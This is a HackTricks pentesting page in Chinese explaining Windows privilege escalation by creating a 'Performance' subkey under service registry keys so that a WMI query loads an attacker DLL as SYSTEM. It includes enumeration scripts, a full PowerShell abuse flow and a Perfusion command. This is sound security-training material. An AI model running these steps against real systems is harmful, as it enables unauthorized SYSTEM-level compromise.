# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>服务注册表上的 AppendData/AddSubdirectory 权限

{{#include ../../banners/hacktricks-training.md}}

**原帖位于** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>摘要

如果你在某个服务注册表项上只有 **`Create Subkey`** / **`AppendData/AddSubdirectory`** 权限，这仍然是一个值得跟进的提权线索。你通常**无法**直接覆盖 `ImagePath`、`ServiceDll` 或其他现有值，但仍可能在以下位置创建 **`Performance`** 子项：

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- 任何其他 **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** 项，只要你的令牌具有 **`KEY_CREATE_SUB_KEY`** 权限

关键在于，Windows 仍支持旧版 **PerfLib V1** 注册模型。如果某个服务有 **`Performance`** 子项，当性能计数器使用者请求数据时，Windows 就可以从那里加载 DLL。

根据 Microsoft 文档，最低限度的注册项为：<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

因此，攻击层面的要点是：**不要因为你只有 `CreateSubKey` 而不是 `SetValue` 权限，就忽略服务注册表发现结果**。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>为何这足以实现代码执行

这些服务通常默认**不存在** `Performance` 子项，因此你需要的基本权限就是 **`KEY_CREATE_SUB_KEY`**。创建该项并添加 `Library`/`Open`/`Collect`/`Close` 后，任何**性能计数器使用者**都可以触发 DLL 加载。<sup>[[3]](#references)</sup>

几个重要细节：

- **`Library`** 值可以指向**完整 DLL 路径**。
- DLL 必须导出 **`OpenPerfData`**、**`CollectPerfData`** 和 **`ClosePerfData`**，并返回 `ERROR_SUCCESS`。
- 代码在**使用者的上下文**中运行，**不一定是在存在漏洞的服务进程本身中运行**。
- 在经典的 `RpcEptMapper` / `Dnscache` 案例中，**WMI 性能查询**可以让 **`wmiprvse.exe`** 以 **`NT AUTHORITY\SYSTEM`** 身份加载 DLL。

这就是为什么在排查时很容易漏掉这种权限利用方式：父服务项并非“完全可写”，但仍然可以被用于攻击。

## <span class="translation-source-anchor" id="quick-enumeration"></span>快速枚举

使用 **AccessChk** 手动快速检查：

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

用于查找在服务项上具有 **`CreateSubKey`** 权限的低权限主体的 PowerShell 示例：

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

实用工具：

- **PrivescCheck**：`Get-ModifiableRegistryPath` 专门用于发现此类问题。<sup>[[3]](#references)</sup>
- **SharpUp**：`SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**：自动完成 DLL 投放、`Performance` 注册、WMI 触发、令牌复制，以及在存在漏洞的旧版目标上的清理（例如：`Perfusion.exe -c cmd -i -k Dnscache`）。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>利用流程

创建 `Performance` 子项并填入所需值：<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

然后触发一个**特权**性能使用者。一个经典示例是对 `Win32_Perf*` 类执行 WMI 查询：<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

操作说明：

- 启动 **`perfmon.exe`** 有助于验证计数器注册是否正确，但这通常只会在**你自己的用户上下文**中加载 DLL。
- 要实现真正的 LPE，请触发一个**特权**使用者，例如 **WMI**。
- 如果你正在编写自己的漏洞利用程序，直接在 DLL 中启动 `cmd.exe` 通常会让你得到一个位于**会话 0**中的 shell。`Perfusion` 通过将特权令牌复制到攻击者会话中以挂起状态创建的进程来解决这个问题。<sup>[[4]](#references)</sup>
- 让 DLL 架构与目标使用者匹配（**x64 系统上使用 x64**）。

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>版本说明 / 最新进展

历史上，内置的弱权限注册表项包括：<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**：`RpcEptMapper` 和 `Dnscache`
- **Windows 8 / Windows Server 2012**：`RpcEptMapper`

`Perfusion` 指出，**2021 年 4 月**的更新移除了已更新的 **Windows 8 / Windows Server 2012** 上较容易的利用途径， 而 **Windows 7 / Windows Server 2008 R2** 仍可通过 **`Dnscache`** 加以利用。<sup>[[4]](#references)</sup>

这一利用原理**并非只存在于历史中**。**2025 年 1 月**，微软修复了一个相关的 AD DS 问题：**`Network Configuration Operators`** 组成员可以在 **`Dnscache`** 和 **`NetBT`** 下创建子项， 并且可以复用同样的 **Performance 计数器 DLL 注册**思路，在受支持的系统上获得 **SYSTEM** 权限。<sup>[[2]](#references)</sup>

因此，现代的通用经验是：只要低权限主体拥有 **`CreateSubKey`** 权限，就应检查其下的 **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** 是否足以创建 **`Performance`** 子项，然后再判断这一发现是否无关紧要。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Microsoft Learn - 创建应用程序的 Performance 项](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Active Directory 域服务权限提升漏洞 (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Windows RpcEptMapper 服务注册表权限配置不安全导致权限提升](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion（利用 RpcEptMapper 注册表项权限漏洞的漏洞利用程序）](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
